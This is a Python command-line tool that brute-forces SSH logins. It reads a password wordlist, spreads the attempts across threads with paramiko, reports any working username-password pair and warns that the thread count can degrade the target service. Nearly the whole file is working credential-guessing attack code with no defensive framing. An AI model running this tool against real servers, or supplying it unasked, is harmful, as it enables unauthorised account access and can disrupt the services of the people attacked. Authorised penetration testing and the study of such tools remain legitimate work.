import click
from paramiko.client import SSHClient
from paramiko import AutoAddPolicy
from paramiko.ssh_exception import AuthenticationException, SSHException, NoValidConnectionsError
import threading
from itertools import batched
from time import sleep

@click.command()
@click.option("--user", help="The user name of server")
@click.option("--user-file", help="The file containing list of possible user names")
@click.option("--password", help="The password to test")
@click.option("--password-file", help="The list of passwords to test against")
@click.option("--show-only-success", help="Displays only the valid credentials if found", is_flag=True)
@click.option("--threads", default=12, help="Amount of threads to use. Default 12")
@click.argument("host")
def start_bruteforce(user, user_file, password, password_file, host, show_only_success, threads):
    if user is not None and password is not None:
        connect_ssh(user, password, host, show_only_success)
    elif user is not None and password_file is not None:
        if threads > 10:
            click.echo("SSH MAX UNAUTHENTICATED CONNECTIONS EXCEEDED. EXPECT SERVICE TO DEGRADE")
        # Only enumerate the passwords for now
        # Divide the length of the array by the number of available threads
        # Each thread executes the `connect_ssh()` function
        passwds = []
        threads_list = []
        with open(password_file, 'r+') as passwd_file:
            passwds = [line.rstrip() for line in passwd_file]
        PASSWD_LEN = len(passwds)
        THREAD_LEN = PASSWD_LEN // threads
        for batch in batched(passwds, THREAD_LEN):
            t = threading.Thread(target=concurrent_connect, args=(user, batch, host, show_only_success,))
            threads_list.append(t)
        
        for thread in threads_list:
            thread.start()
        
        for thread in threads_list:
            thread.join()
        # print("Length of password file: ", THREAD_LEN)

def concurrent_connect(username_list: str | tuple, password_list: str | tuple, host: str, show_only_success: bool):
    # Should be called by the thread
    if type(username_list) is not tuple and type(password_list) is tuple:
        for passwd in password_list:
            if not show_only_success:
                click.echo(f"Trying combination: {username_list} - {passwd}")
            result = connect_ssh(username=username_list, password=passwd, host=host, show_only_success=show_only_success)
            if result:
                exit(0)
                return True
    return False

def connect_ssh(username, password, host, show_only_success, retries=4, interval=5):
    for attempt in range(retries):
        client = SSHClient()
        client.load_system_host_keys()
        client.set_missing_host_key_policy(AutoAddPolicy())
        try:
            # if not show_only_success:
                
            client.connect(hostname=host, username=username, password=password, banner_timeout=200)
            click.echo(f"Possible username - password found: {username} - {password}")
            return True
        except (SSHException, AuthenticationException) as e:
            if type(e) is AuthenticationException:
                client.close()
                return False
            if type(e) is SSHException:
                attempt = attempt+1
                sleep(interval)
        except NoValidConnectionsError:
            click.echo("Unable to connect SSH via port 22.")
            exit(1)
        finally:
            client.close()

if __name__ == "__main__":
    start_bruteforce()

